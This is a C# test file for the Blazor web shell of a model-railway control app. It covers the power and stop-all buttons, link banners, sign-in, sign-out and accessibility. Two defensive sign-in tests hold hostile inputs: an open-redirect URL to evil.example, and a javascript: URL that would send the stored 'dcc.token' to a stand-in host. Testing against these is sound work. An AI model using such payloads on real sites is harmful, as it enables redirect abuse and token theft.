using AngleSharp.Dom;
using Bunit;
using DCCRailway.Client;
using DCCRailway.Controller.Connections;
using DCCRailway.Controller.Connections.Events;
using DCCRailway.Service.Api;
using DCCRailway.Web.Shell;
using DCCRailway.Web.State;
using DCCRailway.Web.Test.Fakes;
using Microsoft.AspNetCore.Components;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Logging;
using Radzen;

using static DCCRailway.Web.Test.Fakes.EventuallyExtensions;

namespace DCCRailway.Web.Test;

[TestFixture]
public class ShellTests {
    private static readonly TimeSpan Wait = TimeSpan.FromSeconds(5);

    private BunitContext _ctx = null!;
    private FakeControl _control = null!;
    private RailwaySession? _session;

    [SetUp]
    public void SetUp() {
        _ctx = new BunitContext();
        _ctx.JSInterop.Mode = JSRuntimeMode.Loose; // Radzen's notifications reach for JS
        _ctx.Services.AddRadzenComponents();
        _ctx.Services.AddSingleton(new DCCRailway.Web.State.StyleChoice(new DCCRailway.Web.Test.Fakes.FakeDeviceStore()));
        _control = new FakeControl();
    }

    [TearDown]
    public async Task TearDown() {
        if (_session is not null) await _session.DisposeAsync();
        await _ctx.DisposeAsync();
        await _control.DisposeAsync();
    }

    // ---- top bar

    [Test]
    public async Task Top_bar_shows_the_layout_name() {
        SetRailway("Chelsea and Balmain", true);
        var cut = await RenderShellAsync();

        var bar = cut.Find(".dcc-topbar");
        Assert.Multiple(() => {
            Assert.That(bar.QuerySelector(".dcc-brand")!.TextContent, Does.Contain("DCCRailway"));
            Assert.That(bar.QuerySelector(".dcc-layout-name")!.TextContent, Is.EqualTo("Chelsea and Balmain"));
            Assert.That(cut.Find("main").TextContent, Does.Contain("The page"), "the page is under the bar");
            Assert.That(cut.FindAll("main"), Has.Count.EqualTo(1));
        });
    }

    [Test]
    public async Task A_layout_with_no_name_is_called_unnamed() {
        SetRailway(null, true);
        var cut = await RenderShellAsync();

        Assert.That(cut.Find(".dcc-layout-name").TextContent, Is.EqualTo("Unnamed layout"));
    }

    [Test]
    public async Task The_top_bar_shows_the_layout_name_and_follows_a_new_snapshot() {
        SetRailway("Config name", true);
        _control.State = _control.State with { Layout = new LayoutSnapshot("club", "Club layout") };
        var cut = await RenderShellAsync();

        var link = cut.Find("a.dcc-layout-name");
        Assert.That((link.TextContent, link.GetAttribute("href")), Is.EqualTo(("Club layout", "layouts")));

        _control.State = _control.State with { Layout = new LayoutSnapshot("home", null) };
        await _control.RaiseAsync(new ServiceRestarted());

        cut.WaitForAssertion(() => Assert.That(cut.Find(".dcc-layout-name").TextContent, Is.EqualTo("home")), TimeSpan.FromSeconds(5));
    }

    [Test]
    public async Task Top_bar_links_to_the_pages_in_order() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        var links = cut.FindAll(".dcc-topbar nav a");
        Assert.That(links.Select(a => (a.TextContent.Trim(), a.GetAttribute("href"))),
            Is.EqualTo(new[] { ("Run trains", "run"), ("Status", "status"), ("Throttle", "throttle"), ("Routes", "routes"), ("Accessories", "accessories"), ("Roster", "roster"),
                ("Connections", "connections"), ("Settings", "settings") }));
    }

    [Test]
    public async Task Power_on_offers_to_turn_power_off() {
        SetRailway("x", true, true);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power on"));
            Assert.That(Power(cut).TextContent.Trim(), Is.EqualTo("Turn power off"));
            Assert.That(Power(cut).HasAttribute("disabled"), Is.False);
            Assert.That(Power(cut).HasAttribute("title"), Is.False, "nothing hides in a tooltip");
        });
        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "SetPowerAsync").Args, Is.EqualTo(new object?[] { false, null })), Wait);
    }

    [Test]
    public async Task Power_off_offers_to_turn_power_on() {
        SetRailway("x", false, false);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power off"));
            Assert.That(Power(cut).TextContent.Trim(), Is.EqualTo("Turn power on"));
        });
        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "SetPowerAsync").Args, Is.EqualTo(new object?[] { true, null })), Wait);
    }

    [Test]
    public async Task Power_not_known_with_connections_offers_to_turn_power_on() {
        SetRailway("x", true, null);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
            Assert.That(Power(cut).TextContent.Trim(), Is.EqualTo("Turn power on"));
            Assert.That(Power(cut).HasAttribute("disabled"), Is.False);
        });
        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "SetPowerAsync").Args, Is.EqualTo(new object?[] { true, null })), Wait);
    }

    /// <summary>One connection on and one off: no connection reported "off" for the whole layout, so it does not say so.</summary>
    [Test]
    public async Task Power_on_and_off_is_partly_on_and_offers_to_turn_power_on() {
        SetRailway("x", true, false);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power partly on"));
            Assert.That(Power(cut).TextContent.Trim(), Is.EqualTo("Turn power on"));
            Assert.That(Power(cut).HasAttribute("disabled"), Is.False);
        });
        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "SetPowerAsync").Args, Is.EqualTo(new object?[] { true, null })), Wait);
    }

    [Test]
    public async Task Power_off_and_not_known_is_not_known() {
        SetRailway("x", false, null);
        var cut = await RenderShellAsync();

        Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
    }

    [Test]
    public async Task Power_partly_on_follows_the_railway() {
        SetRailway("x", true, true);
        var cut = await RenderShellAsync();

        SetRailway("x", true, false); // the fake's reads come from its state; the event says when to read
        await _control.RaiseAsync(new PowerChanged("c1", false));
        cut.WaitForAssertion(() => Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power partly on")), Wait);
        SetRailway("x", false, false);
        await _control.RaiseAsync(new PowerChanged("c0", false));
        cut.WaitForAssertion(() => Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power off")), Wait);
    }

    // ---- sign out

    [Test]
    public async Task No_sign_out_when_no_token_is_used() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        Assert.That(cut.FindAll(".dcc-topbar .dcc-sign-out"), Is.Empty);
    }

    [Test]
    public async Task Sign_out_forgets_the_token_and_goes_to_sign_in() {
        SetRailway("x", true);
        var tokens = new FakeTokenStore { Token = "s3cret" };
        _session = Sessions.New(_control, new FakeServerHandler(), tokens);
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        Assert.That(_session.Status, Is.EqualTo(SessionStatus.Ready));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("status");
        var cut = RenderLayout();

        var signOut = cut.Find(".dcc-topbar button.dcc-sign-out");
        Assert.That(signOut.TextContent.Trim(), Is.EqualTo("Sign out"));
        Assert.That(signOut.GetAttribute("type"), Is.EqualTo("button"));
        signOut.Click();

        cut.WaitForAssertion(() => Assert.That(_session.Status, Is.EqualTo(SessionStatus.NeedsToken)), Wait);
        Assert.Multiple(() => {
            Assert.That(tokens.Token, Is.Null, "gone from storage");
            Assert.That(() => nav.Uri, Does.StartWith(nav.BaseUri + "sign-in").After(5000, 10));
            Assert.That(_control.Disposed, Is.True);
        });
    }

    [Test]
    public async Task Power_not_known_and_not_pressable_with_no_connections() {
        SetRailway("x");
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
            Assert.That(Power(cut).HasAttribute("disabled"), Is.True);
        });
    }

    [Test]
    public async Task The_power_state_describes_the_button() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).Id, Is.Not.Empty);
            Assert.That(Power(cut).GetAttribute("aria-describedby"), Is.EqualTo(PowerState(cut).Id));
            Assert.That(Power(cut).HasAttribute("aria-pressed"), Is.False, "an action, not a toggle");
        });
    }

    [Test]
    public async Task The_power_state_follows_the_railway() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        SetRailway("x", false);
        await _control.RaiseAsync(new PowerChanged("c0", false));

        cut.WaitForAssertion(() => Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power off"));
            Assert.That(Power(cut).TextContent.Trim(), Is.EqualTo("Turn power on"));
        }), Wait);
    }

    [Test]
    public async Task No_snapshot_yet_is_not_known_and_not_an_error() {
        var log = new CapturingLogger<TopBar>();
        _ctx.Services.AddSingleton<ILogger<TopBar>>(log);
        SetRailway("x", true);
        _control.SnapshotError = new InvalidOperationException(StateMirror.UnavailableText);
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
            Assert.That(log.Entries, Is.Empty);
        });
    }

    [Test]
    public async Task Another_failure_to_read_the_railway_is_logged() {
        var log = new CapturingLogger<TopBar>();
        _ctx.Services.AddSingleton<ILogger<TopBar>>(log);
        SetRailway("x", true);
        _control.SnapshotError = new NullReferenceException("a bug");
        var cut = await RenderShellAsync();

        Assert.Multiple(() => {
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo("Power not known"));
            Assert.That(log.Entries, Has.Some.Matches<(LogLevel Level, string Message, Exception? Exception)>(e =>
                e.Level == LogLevel.Error && e.Exception is NullReferenceException));
        });
    }

    [Test]
    public async Task A_failure_that_persists_is_logged_once_until_it_clears() {
        var log = new CapturingLogger<TopBar>();
        _ctx.Services.AddSingleton<ILogger<TopBar>>(log);
        SetRailway("x", true);
        _control.SnapshotError = new NullReferenceException("a bug");
        var cut = await RenderShellAsync();

        await _control.RaiseAsync(new PowerChanged("c0", true));
        await _control.RaiseAsync(new PowerChanged("c0", true));
        cut.WaitForAssertion(() => Assert.That(log.Entries.Count(e => e.Level == LogLevel.Error), Is.EqualTo(1)), Wait);

        _control.SnapshotError = new NullReferenceException("another bug");
        await _control.RaiseAsync(new PowerChanged("c0", true));
        cut.WaitForAssertion(() => Assert.That(log.Entries.Count(e => e.Level == LogLevel.Error), Is.EqualTo(2)), Wait);

        _control.SnapshotError = null;
        await _control.RaiseAsync(new PowerChanged("c0", true));
        _control.SnapshotError = new NullReferenceException("another bug");
        await _control.RaiseAsync(new PowerChanged("c0", true));
        cut.WaitForAssertion(() => Assert.That(log.Entries.Count(e => e.Level == LogLevel.Error), Is.EqualTo(3), "logged again once it had cleared"), Wait);
    }

    [Test]
    public async Task Stop_all_calls_emergency_stop_without_cutting_power() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        var stop = StopAll(cut);
        Assert.That(stop.TextContent.Trim(), Is.EqualTo("Stop all"));
        stop.Click();

        cut.WaitForAssertion(() => Assert.That(_control.Calls.Single(c => c.Method == "EmergencyStopAllAsync").Args, Is.EqualTo(new object?[] { false })), Wait);
    }

    [Test]
    public async Task A_stop_all_that_fails_says_why() {
        SetRailway("x", true);
        _control.OnCall = _ => throw new InvalidOperationException("server unavailable");
        var cut = await RenderShellAsync();

        StopAll(cut).Click();

        cut.WaitForAssertion(() => Assert.That(Notifications(), Has.Some.Matches<NotificationMessage>(m =>
            m.Severity == NotificationSeverity.Error && m.Detail == "server unavailable")), Wait);
        Assert.That(StopAll(cut).HasAttribute("disabled"), Is.False, "still there to press again");
    }

    [Test] // deferred minor of the styling step 2 review: the page went to sign-in and said nothing of the stop
    public async Task A_stop_all_with_a_refused_token_says_it_was_not_sent() {
        SetRailway("x", true);
        _control.OnCall = m => m == "EmergencyStopAllAsync" ? throw new UnauthorizedException("refused") : Task.CompletedTask;
        var cut = await RenderShellAsync();

        StopAll(cut).Click();

        // Polled, not waited on the shell: the shell goes to sign-in meanwhile.
        Assert.That(() => Notifications(), Has.Some.Matches<NotificationMessage>(m =>
            m.Severity == NotificationSeverity.Error && m.Summary == "Stop all was not sent"
            && m.Detail == "The server refused this device's access token. Sign in again, or stop the trains at the command station.").After(5000, 10));
    }

    [Test]
    public async Task A_stop_all_that_some_connections_refused_says_which() {
        SetRailway("x", true);
        _control.EmergencyStopFailures = [new CommandFailed("dcc1", "emergency stop", "not answering")];
        var cut = await RenderShellAsync();

        StopAll(cut).Click();

        cut.WaitForAssertion(() => Assert.That(Notifications(), Has.Some.Matches<NotificationMessage>(m =>
            m.Severity == NotificationSeverity.Error && m.Detail!.Contains("dcc1") && m.Detail.Contains("not answering"))), Wait);
    }

    [Test]
    public async Task A_power_change_that_fails_says_why() {
        SetRailway("x", true);
        _control.OnCall = _ => throw new InvalidOperationException("the command station did not answer");
        var cut = await RenderShellAsync();

        Power(cut).Click();

        cut.WaitForAssertion(() => Assert.That(Notifications(), Has.Some.Matches<NotificationMessage>(m =>
            m.Severity == NotificationSeverity.Error && m.Detail == "the command station did not answer")), Wait);
    }

    [Test]
    public async Task While_the_link_is_lost_power_is_disabled_but_stop_all_is_not() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        await _control.RaiseAsync(new ConnectionStateChanged(RailwayApiClient.ServerConnection, ConnectionState.Faulted, "server unavailable"));

        cut.WaitForAssertion(() => Assert.Multiple(() => {
            Assert.That(Power(cut).HasAttribute("disabled"), Is.True);
            Assert.That(StopAll(cut).HasAttribute("disabled"), Is.False);
        }), Wait);
    }

    // ---- link banner

    [Test]
    public async Task Banner_is_absent_when_live_and_present_when_lost() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();
        Assert.That(cut.FindAll(".dcc-banner"), Is.Empty);

        await _control.RaiseAsync(new ConnectionStateChanged(RailwayApiClient.ServerConnection, ConnectionState.Disconnected, null));

        cut.WaitForAssertion(() => {
            var banner = cut.Find(".dcc-banner");
            Assert.That(banner.TextContent.Trim(), Is.EqualTo("Lost the link to the server. Everything is shown as not known. Trying again."));
            Assert.That(banner.ParentElement!.GetAttribute("role"), Is.EqualTo("status"), "in a status region that is always there, so it is announced");
        }, Wait);

        await _control.RaiseAsync(new ConnectionStateChanged(RailwayApiClient.ServerConnection, ConnectionState.Connected, null));
        cut.WaitForAssertion(() => Assert.That(cut.FindAll(".dcc-banner"), Is.Empty), Wait);
    }

    [Test]
    public async Task Banner_shows_the_restart_reason() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();

        await _control.RaiseAsync(new RestartRequired("turnouts.json: t9 has no connection"));

        cut.WaitForAssertion(() => Assert.That(cut.Find(".dcc-banner").TextContent.Trim(),
            Is.EqualTo("The server needs a restart: turnouts.json: t9 has no connection")), Wait);
    }

    // ---- the layout before the railway is there

    [Test]
    public void While_starting_it_says_connecting() {
        var server = new FakeServerHandler { HoldAuth = new TaskCompletionSource().Task };
        _session = Sessions.New(_control, server);
        _ctx.Services.AddSingleton(_session);

        var cut = RenderLayout();

        Assert.Multiple(() => {
            Assert.That(cut.Find(".dcc-waiting").TextContent, Is.EqualTo("Connecting"));
            Assert.That(cut.Find(".dcc-waiting").ParentElement!.GetAttribute("role"), Is.EqualTo("status"));
            Assert.That(cut.Find(".dcc-waiting").Closest("main.dcc-page"), Is.Not.Null, "padded, and in the main landmark");
            Assert.That(cut.FindAll("main"), Has.Count.EqualTo(1));
            Assert.That(cut.FindAll(".dcc-topbar"), Is.Empty);
            Assert.That(cut.Markup, Does.Not.Contain("The page"));
        });
    }

    [Test]
    public void An_unreachable_server_is_said_so() {
        var server = new FakeServerHandler { AuthFailures = int.MaxValue };
        _session = Sessions.New(_control, server);
        _session.RetryInterval = TimeSpan.FromMinutes(1); // stays unreachable while the test looks
        _ctx.Services.AddSingleton(_session);

        var cut = RenderLayout();

        cut.WaitForAssertion(() => Assert.That(cut.Find(".dcc-waiting").TextContent, Is.EqualTo("Cannot reach the server. Trying again.")), Wait);
    }

    [Test]
    public void Needing_a_token_goes_to_sign_in_and_remembers_the_page() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("status?x=1");

        RenderLayout();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri + "sign-in?return=" + Uri.EscapeDataString("/status?x=1")).After(5000, 10));
    }

    [Test]
    public void The_sign_in_page_has_no_shell_and_does_not_navigate_again() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in");
        var navigations = 0;
        nav.LocationChanged += (_, _) => navigations++;

        var cut = RenderLayout();

        cut.WaitForAssertion(() => Assert.That(_session.Status, Is.EqualTo(SessionStatus.NeedsToken)), Wait);
        Assert.Multiple(() => {
            Assert.That(navigations, Is.EqualTo(0));
            Assert.That(cut.Markup, Does.Contain("The page"));
            Assert.That(cut.FindAll(".dcc-topbar"), Is.Empty);
        });
    }

    [Test]
    public void The_sign_in_page_in_another_case_does_not_navigate_either() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("SIGN-IN");
        var navigations = 0;
        nav.LocationChanged += (_, _) => navigations++;

        var cut = RenderLayout();

        cut.WaitForAssertion(() => Assert.That(_session.Status, Is.EqualTo(SessionStatus.NeedsToken)), Wait);
        Assert.Multiple(() => {
            Assert.That(navigations, Is.EqualTo(0));
            Assert.That(cut.Markup, Does.Contain("The page"));
        });
    }

    [Test]
    public void The_full_shell_takes_a_link_token() {
        SetRailway("x", true);
        var tokens = new FakeTokenStore();
        _ctx.Services.AddSingleton<ITokenStore>(tokens);
        _session = Sessions.New(_control, new FakeServerHandler(), tokens);
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("status#token=s3cret");

        var cut = RenderLayout();

        cut.Eventually(() => Assert.That(_session.Status, Is.EqualTo(SessionStatus.Ready)), Wait);
        Assert.That(tokens.Token, Is.EqualTo("s3cret"));
        Assert.That(nav.Uri, Is.EqualTo(nav.BaseUri + "status"));
    }

    [Test]
    public async Task Signing_in_with_no_return_goes_home() {
        var tokens = new FakeTokenStore();
        _session = Sessions.New(_control, new FakeServerHandler(), tokens);
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in");
        var cut = _ctx.Render<SignIn>(p => p.Add(s => s.Home, "/"));

        cut.Find("input").Change("s3cret");
        cut.Find("form").Submit();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri).After(5000, 10));
    }

    // ---- sign-in page

    [Test]
    public async Task Sign_in_has_a_labelled_token_field_and_a_button() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));

        var cut = _ctx.Render<SignIn>();

        var input = cut.Find("input");
        var label = cut.Find("label");
        Assert.Multiple(() => {
            Assert.That(input.GetAttribute("type"), Is.EqualTo("password"));
            Assert.That(label.TextContent.Trim(), Is.EqualTo("Access token"));
            Assert.That(label.GetAttribute("for"), Is.EqualTo(input.Id).And.Not.Empty);
            Assert.That(cut.Find("button").TextContent.Trim(), Is.EqualTo("Sign in"));
            Assert.That(cut.FindAll(".dcc-sign-in-message"), Is.Empty);
        });
    }

    [Test]
    public async Task Signing_in_goes_back_to_the_page_asked_for() {
        var tokens = new FakeTokenStore();
        _session = Sessions.New(_control, new FakeServerHandler(), tokens);
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in?return=" + Uri.EscapeDataString("/status"));
        var cut = _ctx.Render<SignIn>();

        cut.Find("input").Change("s3cret");
        cut.Find("form").Submit();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri + "status").After(5000, 10));
        Assert.That(tokens.Token, Is.EqualTo("s3cret"));
    }

    [Test]
    public async Task Signing_in_never_goes_to_another_site() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in?return=" + Uri.EscapeDataString("//evil.example/x"));
        var cut = _ctx.Render<SignIn>();

        cut.Find("input").Change("s3cret");
        cut.Find("form").Submit();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri).After(5000, 10));
    }

    [Test]
    public async Task Signing_in_never_runs_a_script_address() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in?return=" + Uri.EscapeDataString("/javascript:fetch('//evil/?'+localStorage['dcc.token'])"));
        var cut = _ctx.Render<SignIn>();

        cut.Find("input").Change("s3cret");
        cut.Find("form").Submit();

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri).After(5000, 10));
    }

    [Test]
    public async Task A_refused_token_is_said_so_on_the_sign_in_page() {
        _session = Sessions.New(_control, new FakeServerHandler());
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var cut = _ctx.Render<SignIn>();

        cut.Find("input").Change("wrong");
        cut.Find("form").Submit();

        cut.WaitForAssertion(() => {
            var message = cut.Find(".dcc-sign-in-message");
            Assert.That(message.TextContent.Trim(), Is.EqualTo("That token was not accepted"));
            Assert.That(message.ParentElement!.GetAttribute("role"), Is.EqualTo("alert"), "in an alert region that is always there");
        }, Wait);
    }

    /// <summary>Loaded directly, the sign-in page waits until the session knows whether a token is needed.</summary>
    [Test]
    public async Task Sign_in_waits_while_the_session_is_starting() {
        var hold = new TaskCompletionSource();
        _session = Sessions.New(_control, new FakeServerHandler { HoldAuth = hold.Task });
        _ctx.Services.AddSingleton(_session);
        var started = _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var cut = _ctx.Render<SignIn>();

        Assert.Multiple(() => {
            Assert.That(cut.FindAll("form"), Is.Empty, "no token form before it is known to be needed");
            Assert.That(cut.Find(".dcc-waiting").TextContent.Trim(), Is.EqualTo("Connecting"));
            Assert.That(cut.Find(".dcc-waiting").ParentElement!.GetAttribute("role"), Is.EqualTo("status"));
        });
        hold.SetResult();
        await started.WaitAsync(Wait);

        cut.WaitForAssertion(() => Assert.That(cut.FindAll("form"), Has.Count.EqualTo(1)), Wait);
        Assert.That(cut.FindAll(".dcc-waiting"), Is.Empty);
    }

    [Test]
    public async Task Sign_in_goes_to_the_status_page_when_no_token_is_needed() {
        _session = Sessions.New(_control, new FakeServerHandler { TokenRequired = false });
        _ctx.Services.AddSingleton(_session);
        var nav = _ctx.Services.GetRequiredService<NavigationManager>();
        nav.NavigateTo("sign-in");
        var cut = _ctx.Render<SignIn>();

        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));

        Assert.That(() => nav.Uri, Is.EqualTo(nav.BaseUri + "status").After(5000, 10));
        Assert.That(cut.FindAll("form"), Is.Empty);
    }

    /// <summary>A second refused attempt clears the message while it runs and says it again, so it is announced again.</summary>
    [Test]
    public async Task A_second_refusal_is_said_again() {
        var server = new FakeServerHandler();
        _session = Sessions.New(_control, server);
        _ctx.Services.AddSingleton(_session);
        await _ctx.Renderer.Dispatcher.InvokeAsync(() => _session.StartAsync(CancellationToken.None));
        var cut = _ctx.Render<SignIn>();
        cut.Find("input").Change("wrong");
        cut.Find("form").Submit();
        cut.WaitForAssertion(() => Assert.That(cut.FindAll(".dcc-sign-in-message"), Has.Count.EqualTo(1)), Wait);

        var hold = new TaskCompletionSource();
        server.HoldAuth = hold.Task;
        cut.Find("input").Change("wrong again");
        cut.Find("form").Submit();

        cut.WaitForAssertion(() => Assert.That(cut.FindAll(".dcc-sign-in-message"), Is.Empty, "cleared while the attempt runs"), Wait);
        hold.SetResult();
        cut.WaitForAssertion(() => Assert.That(cut.Find(".dcc-sign-in-message").TextContent.Trim(), Is.EqualTo("That token was not accepted")), Wait);
    }

    // ---- helpers

    /// <summary>The railway: named <paramref name="name"/>, one connection per power value given (c0, c1, ...).</summary>
    private void SetRailway(string? name, params bool?[] power) {
        var snapshot = FakeControl.SnapshotOf();
        _control.State = snapshot with {
            Config = snapshot.Config with { Name = name },
            Connections = power.Select((p, i) => new ConnectionSnapshot($"c{i}", "Simulator", ConnectionState.Connected, p, null)).ToList()
        };
    }

    [TestCase(true, "on", "Power on")]
    [TestCase(false, "off", "Power off")]
    [TestCase(null, "unknown", "Power not known")]
    public async Task The_power_has_a_lamp_beside_its_words(bool? power, string lamp, string words) {
        SetRailway("x", power, power); // one power for each of two connections
        var cut = await RenderShellAsync();
        var shown = cut.Find(".dcc-topbar .dcc-power-state .dcc-power-lamp");
        Assert.Multiple(() => {
            Assert.That(shown.GetAttribute("aria-hidden"), Is.EqualTo("true"));
            Assert.That(shown.ClassList, Does.Contain($"dcc-power-lamp--{lamp}"));
            Assert.That(PowerState(cut).TextContent.Trim(), Is.EqualTo(words));
        });
    }

    [Test]
    public async Task Power_partly_on_has_a_partly_lamp() {
        SetRailway("x", true, false);
        var cut = await RenderShellAsync();
        Assert.That(cut.Find(".dcc-power-lamp").ClassList, Does.Contain("dcc-power-lamp--partly"));
    }

    [Test]
    public async Task The_brand_has_its_mark() {
        SetRailway("x", true);
        var cut = await RenderShellAsync();
        Assert.That(cut.Find(".dcc-brand-block svg.dcc-brand-mark").GetAttribute("aria-hidden"), Is.EqualTo("true"));
    }

    [Test]
    public async Task The_current_page_is_marked_for_screen_readers() {
        SetRailway("x", true);
        _session = await Sessions.ReadyAsync(_ctx, _control);
        _ctx.Services.GetRequiredService<NavigationManager>().NavigateTo("status");
        var cut = RenderLayout();
        var status = cut.FindAll(".dcc-topbar nav a").Single(a => a.TextContent.Trim() == "Status");
        Assert.Multiple(() => {
            Assert.That(status.GetAttribute("aria-current"), Is.EqualTo("page"));
            Assert.That(cut.FindAll(".dcc-topbar nav a[aria-current]"), Has.Count.EqualTo(1));
        });
    }

    [Test]
    public async Task Power_and_sign_out_are_plain_buttons() {
        SetRailway("x", true, true);
        var cut = await RenderShellAsync();
        Assert.That(Power(cut).ClassList, Does.Contain("dcc-button--plain"));
    }

    private async Task<IRenderedComponent<MainLayout>> RenderShellAsync() {
        _session = await Sessions.ReadyAsync(_ctx, _control);
        return RenderLayout();
    }

    private IRenderedComponent<MainLayout> RenderLayout() =>
        _ctx.Render<MainLayout>(layout => layout.Add(l => l.Body, page => page.AddMarkupContent(0, "<p>The page</p>")));

    private static IElement Power(IRenderedComponent<MainLayout> cut) => cut.Find(".dcc-topbar button.dcc-power");

    private static IElement PowerState(IRenderedComponent<MainLayout> cut) => cut.Find(".dcc-topbar .dcc-power-state");

    private static IElement StopAll(IRenderedComponent<MainLayout> cut) => cut.Find(".dcc-topbar button.dcc-stop-all");

    private IReadOnlyList<NotificationMessage> Notifications() => _ctx.Services.GetRequiredService<NotificationService>().Messages.ToList();
}
